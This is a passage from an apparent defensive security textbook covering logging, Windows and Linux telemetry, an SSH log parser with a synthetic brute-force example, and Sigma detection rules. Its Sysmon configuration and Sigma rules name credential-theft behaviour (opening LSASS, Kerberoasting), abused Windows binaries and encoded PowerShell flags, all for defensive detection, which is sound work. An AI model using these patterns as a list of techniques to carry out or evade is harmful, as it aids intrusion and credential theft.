- **Never expose RDP, SMB or database ports directly to the internet.** Scan your own address ranges regularly to check.
- **Require phishing-resistant MFA** on every remote access path, including the VPN.
- **Patch edge devices first.** Treat a new critical vulnerability in your VPN or firewall as an emergency (Chapter 9). Several national agencies maintain lists of vulnerabilities being exploited in the wild; check them daily.
- **Log and alert** on remote access: new countries, impossible travel, logins outside working hours, many failures followed by a success.
- Move towards ZTNA (Section 4.4) so remote users reach applications rather than the network.

### 4.9 Network access control and wireless

**Network access control** (NAC) decides what a device may do when it plugs in. With **IEEE 802.1X**, the switch port or wireless network asks for a certificate or credentials before granting access, and places the device in the right VLAN. Unknown devices land in a quarantine VLAN with internet access only.

For wireless, use **WPA3-Enterprise** (or WPA2-Enterprise where devices cannot do WPA3) with certificate-based authentication (EAP-TLS) for corporate devices, so there is no shared password to leak. Put guests and IoT on separate SSIDs mapped to their own zones. Shared-key WPA2-Personal networks should never reach internal systems.

### Key points

- Segment the network into zones by function and trust, deny by default and document every rule.
- Keep at least one backup copy immutable or offline, unreachable from production.
- Block workstation-to-workstation traffic; it is how attackers spread.
- Filter outbound traffic: proxy for users, allow-lists for servers, no direct DNS, SMB or RDP to the internet.
- Force clients to your DNS resolvers, use protective DNS and log every query.
- Publish SPF, DKIM and DMARC, and move DMARC to `p=reject` in stages.
- Never expose RDP or SMB to the internet, require phishing-resistant MFA on remote access and patch edge devices first.

### Exercises

1. **(E)** Name three ways a flat network helps a ransomware group, and the segmentation control that addresses each.
2. **(E)** What does `p=none` in a DMARC record do, and why is it only a first step?
3. **(M)** Add a guest Wi-Fi VLAN (`vlan50`) to the zone firewall in Section 4.3 that can reach the internet on TCP 80 and 443 and UDP 443, but nothing internal. Check it with `nft -c -f`.
4. **(M)** A finance application server needs to call one payment provider's API over HTTPS and receive security updates. Write the egress policy for it in plain English, then as rules for your firewall of choice.
5. **(M)** Extend `dmarc_check.py` to fetch the records itself with the `dnspython` library, given only a domain name, and to report a problem when the domain publishes more than one SPF record. Explain why two SPF records break SPF.
6. **(H)** Draw the current network of an organisation you know (or a lab). Propose a zone design, list the rules between zones with a reason for each, and identify the three changes that would most reduce the blast radius of a compromised laptop.


## Chapter 5. Logging and Telemetry

You cannot detect what you do not record, and you cannot investigate what you did not keep. Logging is the foundation of every later part of this book: detection rules run on logs, threat hunts search logs, and incident responders rebuild timelines from logs. This chapter covers what to collect, how to collect it reliably, and how to keep it useful.

### 5.1 What good telemetry looks like

Collecting everything is expensive and buries the signal. Collecting too little leaves you blind. Aim for telemetry that answers the questions an investigator will ask:

- **Who** did it? (user, account, source IP)
- **What** happened? (process started, file changed, login, network connection)
- **Where**? (host name, application, cloud account)
- **When**? (an accurate, time-zone-aware timestamp)
- **How**? (command line, parent process, authentication method)

A useful way to decide priorities is to map sources to ATT&CK data sources and to the detections you want to write (Chapter 6). Start with the sources that cover the most attacker behaviour for the least cost:

| Priority | Source | Why it matters |
| --- | --- | --- |
| 1 | Identity provider and domain controller authentication logs | Almost every attack uses accounts |
| 1 | Endpoint process creation with command lines (EDR, Sysmon, auditd) | Shows what attackers run |
| 1 | Cloud control-plane audit logs (Chapter 11) | Every cloud change is an API call |
| 2 | DNS queries and web proxy logs | Command and control and phishing leave traces here |
| 2 | Email gateway logs | Most attacks begin with email |
| 2 | VPN, remote access and firewall logs | The edge is where intrusions start |
| 3 | Network flow and NSM logs (Chapter 7) | Lateral movement and exfiltration |
| 3 | Application and database logs | Fraud, data access, web attacks |

### 5.2 Time: get it right first

An investigation lines up events from many systems. If clocks disagree by even a few minutes, the timeline becomes wrong or impossible to build. Every system must synchronise time with internal NTP servers, which in turn use reliable external sources:

```text
# /etc/chrony/chrony.conf (excerpt): every host syncs to two internal time servers
server ntp1.corp.example iburst
server ntp2.corp.example iburst
makestep 1.0 3
rtcsync
```

`chronyd -p -f file` prints a parsed configuration as a quick check. Store and display timestamps in **UTC** with an explicit offset (`2026-12-22T14:11:30+00:00`), and convert to local time only when presenting to people. Windows domain members take time from domain controllers automatically; make sure the domain controller holding the PDC emulator role syncs to a reliable source.

### 5.3 Windows logging

Default Windows logging misses much of what defenders need. Turn on the **advanced audit policy** through Group Policy. This script sets the most important subcategories on one machine for testing (checked with the PowerShell parser, not run here):

```powershell
# Advanced audit policy for workstations and servers (run elevated). Not run here.
# In production set these through Group Policy: Computer Configuration > Policies >
# Windows Settings > Security Settings > Advanced Audit Policy Configuration.
auditpol /set /subcategory:"Logon" /success:enable /failure:enable
auditpol /set /subcategory:"Special Logon" /success:enable
auditpol /set /subcategory:"Process Creation" /success:enable
auditpol /set /subcategory:"User Account Management" /success:enable /failure:enable
auditpol /set /subcategory:"Security Group Management" /success:enable
auditpol /set /subcategory:"Kerberos Authentication Service" /success:enable /failure:enable
auditpol /set /subcategory:"Kerberos Service Ticket Operations" /success:enable /failure:enable
auditpol /set /subcategory:"Security System Extension" /success:enable
auditpol /set /subcategory:"Audit Policy Change" /success:enable

# Include the full command line in event 4688
New-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit' `
    -Name ProcessCreationIncludeCmdLine_Enabled -PropertyType DWord -Value 1 -Force

# Bigger Security log so events are not overwritten before they are collected (1 GB)
wevtutil sl Security /ms:1073741824
```

The Windows event IDs every analyst should know:

| Event ID | Log | Meaning | Why it matters |
| --- | --- | --- | --- |
| 4624 | Security | Successful logon (with logon type) | Lateral movement, unusual access |
| 4625 | Security | Failed logon | Password guessing and spraying |
| 4648 | Security | Logon with explicit credentials | `runas`, credential misuse |
| 4672 | Security | Special privileges assigned at logon | Admin logons |
| 4688 | Security | Process created (with command line once enabled) | What ran, and who started it |
| 4697 / 7045 | Security / System | Service installed | Persistence, remote execution tools |
| 4698 | Security | Scheduled task created | Persistence |
| 4720 | Security | User account created | Backdoor accounts |
| 4728 / 4732 / 4756 | Security | Member added to a global / local / universal security group | Privilege escalation |
| 4768 / 4769 | Security (DC) | Kerberos TGT / service ticket requested | Kerberoasting, unusual ticket requests |
| 4771 / 4776 | Security (DC) | Kerberos pre-auth failed / NTLM credential validation | Password attacks |
| 1102 | Security | Security log cleared | Attackers covering tracks |
| 4104 | PowerShell/Operational | Script block logged | Malicious PowerShell, even obfuscated |

Logon types in event 4624 tell you *how* someone logged on. The common ones are 2 (interactive, at the keyboard), 3 (network, such as a file share), 4 (batch, scheduled task), 5 (service), 7 (unlock), 9 (new credentials, as with `runas /netonly`), 10 (remote interactive, RDP) and 11 (cached interactive). A type 10 logon to a domain controller from a workstation is far more interesting than a type 3 logon to a file server.

### 5.4 Sysmon

**Sysmon** (System Monitor), a free Microsoft Sysinternals tool, adds much richer endpoint telemetry to the Windows event log: process creation with hashes and parent details, network connections per process, process access (such as reading LSASS), registry changes, DNS queries per process and more. If you do not have an EDR product, Sysmon is the most valuable free addition you can make. Even with EDR, Sysmon data in your SIEM is useful because you control it.

Sysmon is driven by an XML configuration that decides what to include and exclude. Do not write one from scratch: start from a community configuration such as SwiftOnSecurity's `sysmon-config` or Olaf Hartong's `sysmon-modular`, and tune it to your environment. This excerpt shows the shape and the high-value event types (the XML was checked for well-formedness; the schema version must match your Sysmon release, which `sysmon -s` prints):

```xml
<Sysmon schemaversion="4.90">
  <HashAlgorithms>SHA256,IMPHASH</HashAlgorithms>
  <CheckRevocation/>
  <EventFiltering>
    <!-- Event 1: log every process creation except a few very noisy, known-good ones -->
    <RuleGroup name="ProcessCreate" groupRelation="or">
      <ProcessCreate onmatch="exclude">
        <Image condition="is">C:\Windows\System32\conhost.exe</Image>
      </ProcessCreate>
    </RuleGroup>
    <!-- Event 3: network connections from programs that rarely need the network -->
    <RuleGroup name="NetworkConnect" groupRelation="or">
      <NetworkConnect onmatch="include">
        <Image condition="end with">\powershell.exe</Image>
        <Image condition="end with">\rundll32.exe</Image>
        <Image condition="end with">\regsvr32.exe</Image>
        <Image condition="end with">\mshta.exe</Image>
        <Image condition="end with">\certutil.exe</Image>
      </NetworkConnect>
    </RuleGroup>
    <!-- Event 10: anything opening LSASS (credential theft) -->
    <RuleGroup name="ProcessAccess" groupRelation="or">
      <ProcessAccess onmatch="include">
        <TargetImage condition="is">C:\Windows\System32\lsass.exe</TargetImage>
      </ProcessAccess>
    </RuleGroup>
    <!-- Event 13: autorun registry keys (persistence) -->
    <RuleGroup name="RegistryEvent" groupRelation="or">
      <RegistryEvent onmatch="include">
        <TargetObject condition="contains">\CurrentVersion\Run</TargetObject>
        <TargetObject condition="contains">\Services\</TargetObject>
      </RegistryEvent>
    </RuleGroup>
    <!-- Event 22: all DNS queries -->
    <RuleGroup name="DnsQuery" groupRelation="or">
      <DnsQuery onmatch="exclude"/>
    </RuleGroup>
  </EventFiltering>
</Sysmon>
```

Install with `sysmon64.exe -accepteula -i sysmonconfig.xml`, and update the configuration later with `sysmon64.exe -c sysmonconfig.xml`. Events go to `Microsoft-Windows-Sysmon/Operational`. The most used Sysmon event IDs are 1 (process create), 3 (network connection), 7 (image loaded), 8 (CreateRemoteThread), 10 (process access), 11 (file create), 13 (registry value set) and 22 (DNS query).

### 5.5 Linux logging

On Linux, logs come from three main places:

- **journald and syslog**: system and application messages, including authentication in `/var/log/auth.log` on Debian and Ubuntu (`/var/log/secure` on Red Hat family systems).
- **auditd**: kernel-level audit events, configured in Chapter 2.
- **Application logs**: web servers, databases and your own software, often in `/var/log/<app>/`.

Make journald logs persistent, so they survive a reboot, by setting `Storage=persistent` in `/etc/systemd/journald.conf`. Then forward everything centrally. Logs left only on the host are the first thing an attacker deletes.

This rsyslog drop-in forwards all syslog messages, plus the audit log, to a central collector as JSON over TLS. The disk-assisted queue holds up to 1 GB if the collector is unreachable, so an outage does not lose events:

```text
# /etc/rsyslog.d/60-forward.conf
# Forward all logs to the central collector over TLS with a disk-backed queue,
# so nothing is lost if the collector is down for a while.
global(DefaultNetstreamDriverCAFile="/etc/ssl/certs/corp-logging-ca.pem")
module(load="imfile")

# Also pick up the audit log, which auditd writes outside syslog
input(type="imfile" File="/var/log/audit/audit.log" Tag="auditd:" Facility="local6")

template(name="JsonLine" type="list" option.jsonf="on") {
    property(outname="@timestamp" name="timereported" dateFormat="rfc3339" format="jsonf")
    property(outname="host" name="hostname" format="jsonf")
    property(outname="program" name="programname" format="jsonf")
    property(outname="severity" name="syslogseverity-text" format="jsonf")
    property(outname="facility" name="syslogfacility-text" format="jsonf")
    property(outname="message" name="msg" format="jsonf")
}

action(type="omfwd" target="logs.corp.example" port="6514" protocol="tcp"
       template="JsonLine"
       StreamDriver="gtls" StreamDriverMode="1"
       StreamDriverAuthMode="x509/name" StreamDriverPermittedPeers="logs.corp.example"
       queue.type="LinkedList" queue.filename="fwd_central"
       queue.maxDiskSpace="1g" queue.saveOnShutdown="on"
       action.resumeRetryCount="-1")
```

`rsyslogd -N1` validates the whole configuration without starting the daemon. On the test machine, with the `rsyslog-gnutls` package installed and a test CA file in place, validation passed:

```text
$ sudo rsyslogd -N1
rsyslogd: version 8.2312.0, config validation run (level 1), master config /etc/rsyslog.conf
rsyslogd: End of config validation run. Bye.
```

Modern alternatives to rsyslog for shipping are Fluent Bit, Vector and the Elastic Agent or OpenTelemetry Collector. The principles are the same: encrypt in transit, buffer to disk, and monitor the shipper so you notice when a host stops sending.

### 5.6 Normalising logs

Different products describe the same event differently. One calls the source address `src_ip`, another `client`, a third `SourceAddress`. Detection rules and searches become painful unless events are **normalised** into a common schema. The most widely used schemas are the **Elastic Common Schema** (ECS, now merged with OpenTelemetry semantic conventions), the **Open Cybersecurity Schema Framework** (OCSF) used by AWS Security Lake and many vendors, Splunk's Common Information Model and Microsoft Sentinel's ASIM.

Most SIEMs normalise common sources for you. When they do not, a small parser is easy. This script turns `sshd` lines from `auth.log` into ECS-style JSON:

```python
#!/usr/bin/env python3
"""auth_to_json.py: turn sshd lines from /var/log/auth.log into structured JSON events.

Field names follow the Elastic Common Schema (ECS) so the events line up with
other sources in a SIEM. Usage: python3 auth_to_json.py auth.log > events.jsonl
"""
import json
import re
import sys

LINE = re.compile(r"^(?P<ts>\S+) (?P<host>\S+) sshd\[(?P<pid>\d+)\]: (?P<msg>.*)$")
PATTERNS = [
    # (regex, event.action, event.outcome)
    (re.compile(r"Accepted (?P<method>\S+) for (?P<user>\S+) from (?P<ip>\S+) port (?P<port>\d+)"),
     "ssh_login", "success"),
    (re.compile(r"Failed (?P<method>\S+) for invalid user (?P<user>\S+) from (?P<ip>\S+) port (?P<port>\d+)"),
     "ssh_login_invalid_user", "failure"),
    (re.compile(r"Failed (?P<method>\S+) for (?P<user>\S+) from (?P<ip>\S+) port (?P<port>\d+)"),
     "ssh_login", "failure"),
]


def parse(line):
    m = LINE.match(line.rstrip("\n"))
    if not m:
        return None
    for regex, action, outcome in PATTERNS:
        d = regex.search(m["msg"])
        if d:
            return {
                "@timestamp": m["ts"],
                "host": {"name": m["host"]},
                "process": {"name": "sshd", "pid": int(m["pid"])},
                "event": {"category": ["authentication"], "action": action, "outcome": outcome},
                "user": {"name": d["user"]},
                "source": {"ip": d["ip"], "port": int(d["port"])},
                "ssh": {"method": d["method"]},
                "message": m["msg"],
            }
    return None


if __name__ == "__main__":
    with open(sys.argv[1], encoding="utf-8", errors="replace") as f:
        for line in f:
            event = parse(line)
            if event:
                print(json.dumps(event))
```

### 5.7 Worked example: reading SSH authentication logs

We ran the parser on a day of synthetic `auth.log` from a server called `web01`. The raw lines for one source look like this:

```text
2026-12-22T14:10:00.000000+00:00 web01 sshd[1044]: Failed password for deploy from 203.0.113.77 port 40000 ssh2
2026-12-22T14:10:07.000000+00:00 web01 sshd[1045]: Failed password for deploy from 203.0.113.77 port 40001 ssh2
...
2026-12-22T14:11:17.000000+00:00 web01 sshd[1055]: Failed password for deploy from 203.0.113.77 port 40011 ssh2
2026-12-22T14:11:30.000000+00:00 web01 sshd[1056]: Accepted password for deploy from 203.0.113.77 port 40100 ssh2
2026-12-22T14:11:35.000000+00:00 web01 sshd[1057]: pam_unix(sshd:session): session opened for user deploy(uid=1002) by deploy(uid=0)
```

After parsing, each event is structured. The successful login becomes:

```json
{
    "@timestamp": "2026-12-22T14:11:30.000000+00:00",
    "host": {
        "name": "web01"
    },
    "process": {
        "name": "sshd",
        "pid": 1056
    },
    "event": {
        "category": [
            "authentication"
        ],
        "action": "ssh_login",
        "outcome": "success"
    },
    "user": {
        "name": "deploy"
    },
    "source": {
        "ip": "203.0.113.77",
        "port": 40100
    },
    "ssh": {
        "method": "password"
    },
    "message": "Accepted password for deploy from 203.0.113.77 port 40100 ssh2"
}
```

Structured events make questions one-liners. With `jq`, count failures by source and list successful logins by user, source and method:

```text
$ python3 auth_to_json.py auth.log > events.jsonl
$ jq -r 'select(.event.outcome=="failure") | .source.ip' events.jsonl | sort | uniq -c | sort -rn
     40 198.51.100.23
     12 203.0.113.77
$ jq -r 'select(.event.outcome=="success") | [.user.name, .source.ip, .ssh.method] | @tsv' events.jsonl | sort | uniq -c
      3 alice	10.0.30.15	publickey
      1 deploy	203.0.113.77	password
```

The 40 failures from `198.51.100.23` are internet background noise: a scanner trying `root`, `admin` and other default names, none of which worked. The 12 failures from `203.0.113.77` are different. They target one real account, `deploy`, and end in a successful **password** login from an external address, while every legitimate login that day used a key from the admin network. That pattern, many failures followed by a success from the same source, is a classic brute-force success and should be treated as a probable compromise. It also shows that `web01` was never hardened as in Chapter 2: with `PasswordAuthentication no` the attack could not have worked. Chapter 6 turns this pattern into a detection rule.

### 5.8 Retention, storage and protection

Keep logs long enough to investigate. Attackers often go unnoticed for weeks; reports on intrusions regularly find median dwell times of one to several weeks, with a long tail of months. A common pattern is:

| Tier | Period | Storage | Use |
| --- | --- | --- | --- |
| Hot | 30 to 90 days | SIEM, fully indexed | Detection, triage, most investigations |
| Warm | 90 days to 1 year | Cheaper searchable storage | Hunting, longer investigations |
| Cold | 1 year or more | Compressed object storage, possibly immutable | Legal, regulatory and late-discovered incidents |

Check regulatory requirements too: PCI DSS requires at least a year of audit logs with three months immediately available, and many sector rules and national laws set their own periods.

Protect logs from tampering. Send them off the host quickly, restrict who can delete them in the SIEM, keep cold copies on immutable storage, and alert on attempts to stop logging (Windows event 1102 and 104, auditd configuration changes, a host going silent).

Estimate volume before you buy. A rough rule: a Windows workstation with Sysmon and a sensible configuration produces tens of megabytes of events a day; a busy domain controller or firewall produces gigabytes. Multiply by host count and retention, and remember that most SIEMs charge by volume ingested.

### 5.9 Watching the watchers

The most common logging failure is silence: an agent crashes, a certificate expires or someone changes a firewall rule, and a source stops sending without anyone noticing. Build a **log source health** check into your SIEM: for each important source, alert if it has sent nothing for longer than normal (an hour for a domain controller, a day for a quiet server). Review the list of sources against your asset inventory each quarter to find systems that were never onboarded.

### Key points

- Prioritise identity, endpoint process, cloud audit, DNS, proxy and email logs.
- Synchronise every clock and store timestamps in UTC with an offset.
- Turn on Windows advanced auditing with command lines, PowerShell script block logging and Sysmon.
- Forward logs off the host immediately, encrypted and buffered to disk.
- Normalise events to a common schema so searches and rules work across sources.
- Keep logs long enough to catch slow intrusions, protect them from tampering and alert when a source goes silent.

### Exercises

1. **(E)** Which Windows event ID records a new process, and what must you enable to see its command line?
2. **(E)** What logon type in event 4624 indicates an RDP session, and why is that interesting on a domain controller?
3. **(M)** Extend `auth_to_json.py` to parse `Invalid user <name> from <ip> port <port>` lines and `Disconnected from authenticating user <name> <ip> port <port> [preauth]` lines, with suitable `event.action` values. Test it with sample lines.
4. **(M)** Your SIEM ingests 2,000 workstations at 40 MB a day each, 20 servers at 500 MB a day each and 2 domain controllers at 3 GB a day each. Calculate daily ingest and the storage needed for 90 days hot. If compression in cold storage is 10 to 1, how much cold storage does one year need?
5. **(M)** Write a jq command that lists, for each source IP, the number of distinct user names it tried. Explain how the result separates password spraying (one password, many users) from brute force (many passwords, one user).
6. **(H)** Design the logging plan for a 300-person company with Microsoft 365, 200 Windows laptops, 15 Linux servers in AWS and a VPN. List each source, what you collect, how it reaches the SIEM, retention, and which ATT&CK tactics it helps detect.


## Chapter 6. SIEM and Detection Engineering

Logs on their own detect nothing. Something has to read them and decide which events deserve a human's attention. This chapter covers the platform that does that, the security information and event management system (SIEM), and the craft of writing, testing and maintaining the rules it runs, known as **detection engineering**. You will write rules in Sigma, the vendor-neutral detection format, convert them for two SIEMs, and test them like code.

### 6.1 What a SIEM does

A SIEM collects events from many sources and gives analysts one place to search, correlate and respond. Whatever the product (Splunk, Microsoft Sentinel, Elastic Security, Google SecOps, Wazuh, OpenSearch and others), it does the same jobs:

1. **Ingest** events from agents, syslog, cloud APIs and files.
2. **Parse and normalise** them into fields (Chapter 5).
3. **Enrich** them with context: asset owner and criticality, user department, threat intelligence, geolocation.
4. **Store and index** them for fast search over the retention period.
5. **Detect**: run rules on a schedule or in real time and raise alerts.
6. **Support response**: group alerts into cases, show related events and trigger automated actions.

Many teams add **SOAR** (security orchestration, automation and response) to automate repetitive steps: enrich an alert with reputation data, look up the user's manager, disable an account or isolate a host after a human approves. Modern SIEMs include much of this.

The SIEM is only as good as what goes in and what rules it runs. A common failure is an expensive SIEM full of data with a handful of vendor default rules nobody tuned. The rest of this chapter is about avoiding that.

### 6.2 Types of detection

| Type | How it works | Example | Strength | Weakness |
| --- | --- | --- | --- | --- |
| Signature or indicator | Match a known-bad value | Connection to a known malicious IP | Simple, precise | Attackers change indicators easily |
| Behavioural | Match a pattern of activity | Word starting PowerShell | Lasts longer, catches new tools | Needs tuning for local quirks |
| Threshold and correlation | Count or sequence events | 10 failed logins then a success | Finds multi-step attacks | Choosing thresholds is hard |
| Anomaly | Compare against a baseline | A user downloading 50 times their normal volume | Finds the unknown | Noisy; needs good baselines |

Recall the Pyramid of Pain from Chapter 1. Indicator matching has its place, especially for fresh threat intelligence, but most of your engineering effort should go into behavioural and correlation rules, which attackers cannot dodge by changing a file hash.

### 6.3 The detection engineering lifecycle

Treat detections like software. Each one moves through a lifecycle:

1. **Requirement.** What threat are we trying to catch, and why? Sources: a threat model, a recent incident, threat intelligence, an ATT&CK coverage gap, a red team finding.
2. **Research.** How does the technique work, which logs show it, and what does normal activity look like in our environment?
3. **Write** the rule, with a clear description, references, ATT&CK tags, known false positives and a severity.
4. **Test** against events that should fire and events that should not, and ideally against a live simulation of the technique in a lab (Chapter 15).
5. **Deploy**, often in a silent or "monitor" mode first to measure volume.
6. **Tune** using analyst feedback: add filters for proven benign cases, adjust thresholds.
7. **Review and retire.** Rules that never fire, always fire or no longer match the environment are reviewed regularly.

Write a short **response guide** with every rule: what the alert means, how to triage it, which other logs to check and what to do if it is real. An alert without guidance wastes the analyst's first ten minutes.

### 6.4 Detection as code

Keep rules in a Git repository, not only in the SIEM's web interface. That gives you peer review through pull requests, a history of every change, automated tests in continuous integration (CI) and the ability to rebuild your detection content from scratch. A typical repository layout:

```text
detections/
  rules/
    windows/  linux/  cloud/  network/
  tests/                 # sample events: should fire / should not fire
  pipelines/             # field mappings for each SIEM
  docs/response/         # one response guide per rule
  .github/workflows/     # CI: lint, convert, test, deploy
```

On each pull request, CI checks the rule syntax, runs the unit tests and converts the rule for every SIEM you use. On merge to the main branch, it deploys the converted queries through the SIEM's API.

### 6.5 Sigma: one rule, many SIEMs

**Sigma** is an open, YAML-based format for describing detections independently of any SIEM. The community maintains thousands of rules in the SigmaHQ repository, and the `pySigma` library and `sigma-cli` tool convert them into the query languages of most SIEMs. Writing in Sigma means your detections survive a change of SIEM, and you can use community rules as starting points.

A Sigma rule has metadata, a `logsource` saying which kind of log it applies to, and a `detection` section with named **selections** and a **condition** that combines them. Here is a rule that detects an Office application starting a command shell, a classic sign of a malicious macro:

```yaml
title: Office Application Spawns a Command Shell
id: 6f3c1a52-8d0e-4b7a-9a61-2c4f0e9b7d11
status: stable
description: |
  Detects Word, Excel, PowerPoint or Outlook starting a command interpreter or script host,
  a common sign of a malicious macro or exploit in a document.
references:
  - https://attack.mitre.org/techniques/T1204/002/
author: Defensive Security and Incident Response (book example)
date: 2026-12-23
tags:
  - attack.execution
  - attack.t1204.002
  - attack.t1059
logsource:
  category: process_creation
  product: windows
detection:
  selection_parent:
    ParentImage|endswith:
      - '\WINWORD.EXE'
      - '\EXCEL.EXE'
      - '\POWERPNT.EXE'
      - '\OUTLOOK.EXE'
  selection_child:
    Image|endswith:
      - '\cmd.exe'
      - '\powershell.exe'
      - '\pwsh.exe'
      - '\wscript.exe'
      - '\cscript.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
      - '\regsvr32.exe'
  condition: selection_parent and selection_child
falsepositives:
  - Some line-of-business add-ins that call scripts; add them as filters after review
level: high
```

How to read it:

- A selection that is a **map** (key: value pairs) requires all of its fields to match (AND).
- A **list** of values for one field means any one of them (OR).
- **Modifiers** after a pipe change how a value matches: `endswith`, `startswith`, `contains`, `all`, `cidr`, `re`, `windash` and others.
- The **condition** combines selections with `and`, `or`, `not` and patterns such as `all of selection_*` or `1 of filter_*`.
- Matching is case-insensitive by default.

`sigma-cli` converts the rule for a specific SIEM. A **processing pipeline** maps Sigma's generic field names to that SIEM's fields. For Splunk with the Windows pipeline, and for Elasticsearch with the ECS Windows mapping:

```text
$ sigma convert -t splunk -p splunk_windows rules/win_office_spawns_shell.yml
(ParentImage IN ("*\\WINWORD.EXE", "*\\EXCEL.EXE", "*\\POWERPNT.EXE", "*\\OUTLOOK.EXE")) (Image IN ("*\\cmd.exe", "*\\powershell.exe", "*\\pwsh.exe", "*\\wscript.exe", "*\\cscript.exe", "*\\mshta.exe", "*\\rundll32.exe", "*\\regsvr32.exe"))
$ sigma convert -t lucene -p ecs_windows rules/win_office_spawns_shell.yml
(process.parent.executable:(*\\WINWORD.EXE OR *\\EXCEL.EXE OR *\\POWERPNT.EXE OR *\\OUTLOOK.EXE)) AND (process.executable:(*\\cmd.exe OR *\\powershell.exe OR *\\pwsh.exe OR *\\wscript.exe OR *\\cscript.exe OR *\\mshta.exe OR *\\rundll32.exe OR *\\regsvr32.exe))
```

Note how the ECS pipeline renamed `ParentImage` to `process.parent.executable`. That mapping is exactly the work you would otherwise do by hand for each SIEM.

### 6.6 More rules

**Encoded PowerShell.** Attackers often pass PowerShell a Base64-encoded command (`-EncodedCommand`, which PowerShell accepts abbreviated to `-enc`, `-e` and other forms) to hide what it does. This rule also checks `OriginalFileName`, which Windows records from the program's embedded metadata, so renaming `powershell.exe` does not evade it. The `windash` modifier matches both `-` and `/` and the Unicode dash characters attackers use to dodge naive rules. A filter removes a known management tool:

```yaml
title: PowerShell Started With an Encoded Command
id: 0b8f4d7e-3c21-4e5a-8f90-7a1d2b6c4e33
status: stable
description: Detects PowerShell launched with a Base64-encoded command, often used to hide malicious code.
references:
  - https://attack.mitre.org/techniques/T1059/001/
  - https://attack.mitre.org/techniques/T1027/010/
author: Defensive Security and Incident Response (book example)
date: 2026-12-23
tags:
  - attack.execution
  - attack.t1059.001
  - attack.defense-evasion
  - attack.t1027.010
logsource:
  category: process_creation
  product: windows
detection:
  selection_image:
    - Image|endswith:
        - '\powershell.exe'
        - '\pwsh.exe'
    - OriginalFileName:
        - 'PowerShell.EXE'
        - 'pwsh.dll'
  selection_flag:
    CommandLine|contains|windash:
      - ' -e '
      - ' -en '
      - ' -enc '
      - ' -enco'
      - ' -ec '
  filter_sccm:
    ParentImage|endswith: '\CCM\CcmExec.exe'
  condition: all of selection_* and not filter_sccm
falsepositives:
  - Management and deployment tools; review and filter by parent process
level: medium
```

Converted for Splunk, the `windash` modifier expands into every dash variant, which shows why writing it by hand is error-prone:

```text
(Image IN ("*\\powershell.exe", "*\\pwsh.exe") OR OriginalFileName IN ("PowerShell.EXE", "pwsh.dll")) (CommandLine="* -e *" OR CommandLine="* /e *" OR CommandLine="* –e *" OR CommandLine="* —e *" OR CommandLine="* ―e *" OR CommandLine="* -en *" OR CommandLine="* /en *" OR CommandLine="* –en *" OR CommandLine="* —en *" OR CommandLine="* ―en *" OR CommandLine="* -enc *" OR CommandLine="* /enc *" OR CommandLine="* –enc *" OR CommandLine="* —enc *" OR CommandLine="* ―enc *" OR CommandLine="* -enco*" OR CommandLine="* /enco*" OR CommandLine="* –enco*" OR CommandLine="* —enco*" OR CommandLine="* ―enco*" OR CommandLine="* -ec *" OR CommandLine="* /ec *" OR CommandLine="* –ec *" OR CommandLine="* —ec *" OR CommandLine="* ―ec *") NOT ParentImage="*\\CCM\\CcmExec.exe"
```

**Kerberoasting.** When an attacker requests service tickets to crack offline (Chapter 3), they usually ask for RC4 encryption because it is much faster to crack. In a domain that otherwise uses AES, a successful ticket request with encryption type `0x17` (RC4) for a user service account stands out:

```yaml
title: Kerberos Service Ticket Requested With RC4 Encryption
id: 9d2e7c41-5f6a-4b83-a1c0-4e8b3d2f6a77
status: test
description: |
  Detects service tickets issued with RC4 encryption (type 0x17). Modern domains use AES,
  so RC4 requests for user service accounts often mean Kerberoasting.
references:
  - https://attack.mitre.org/techniques/T1558/003/
author: Defensive Security and Incident Response (book example)
date: 2026-12-23
tags:
  - attack.credential-access
  - attack.t1558.003
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4769
    TicketEncryptionType: '0x17'
    Status: '0x0'
  filter_machine_and_krbtgt:
    - ServiceName|endswith: '$'
    - ServiceName: 'krbtgt'
  condition: selection and not filter_machine_and_krbtgt
falsepositives:
  - Old systems or applications that only support RC4; fix them, then filter
level: medium
```

Converted for Splunk and for Elasticsearch's ES|QL language:

```text
source="WinEventLog:Security" EventCode=4769 TicketEncryptionType="0x17" Status="0x0" NOT (ServiceName IN ("*$", "krbtgt"))

from * metadata _id, _index, _version | where to_lower(`winlog.channel`)=="security" and `event.code`=="4769" and to_lower(`winlog.event_data.TicketEncryptionType`)=="0x17" and to_lower(`winlog.event_data.Status`)=="0x0" and not (ends_with(`service.name`, "$") or to_lower(`service.name`)=="krbtgt")
```

**SSH password login from outside.** For the Linux events normalised in Chapter 5, this rule fires on any successful password login from a non-internal address. On servers configured for keys only, as in Chapter 2, this should never happen, so the rule is precise:

```yaml
title: SSH Password Login From an External Address
id: 4a7b9e10-2c3d-4f56-8e71-b9a0c1d2e3f4
status: experimental
description: Detects a successful SSH login with a password from outside the internal ranges, on servers that should only accept keys.
author: Defensive Security and Incident Response (book example)
date: 2026-12-23
tags:
  - attack.initial-access
  - attack.t1078
  - attack.credential-access
  - attack.t1110
logsource:
  product: linux
  service: sshd
detection:
  selection:
    event.action: ssh_login
    event.outcome: success
    ssh.method: password
  filter_internal:
    source.ip|cidr:
      - '10.0.0.0/8'
      - '172.16.0.0/12'
      - '192.168.0.0/16'
  condition: selection and not filter_internal
falsepositives:
  - Break-glass access over a password; there should be very few
level: high
```

Because our parser already produced ECS field names, no pipeline is needed:

```text
$ sigma convert -t lucene --without-pipeline rules/lnx_ssh_password_login_external.yml
(event.action:ssh_login AND event.outcome:success AND ssh.method:password) AND (NOT (source.ip:10.0.0.0\/8 OR source.ip:172.16.0.0\/12 OR source.ip:192.168.0.0\/16))
```

### 6.7 Correlation rules

Some attacks are only visible as a sequence. Sigma version 2 adds **correlation rules** that count or order the results of other rules. This file defines two simple building-block rules, counts failures per source address, and then fires when ten or more failures are followed by a success from the same address within ten minutes:

```yaml
title: SSH Login Failure
name: ssh_login_failure
id: 1c2d3e4f-5a6b-4c7d-8e9f-0a1b2c3d4e5f
status: experimental
description: One failed SSH login (building block for the correlation below).
logsource:
  product: linux
  service: sshd
detection:
  selection:
    event.action|startswith: ssh_login
    event.outcome: failure
  condition: selection
level: informational
---
title: SSH Login Success
name: ssh_login_success
id: 2d3e4f5a-6b7c-4d8e-9f0a-1b2c3d4e5f6a
status: experimental
description: One successful SSH login (building block for the correlation below).
logsource:
  product: linux
  service: sshd
detection:
  selection:
    event.action: ssh_login
    event.outcome: success
  condition: selection
level: informational
---
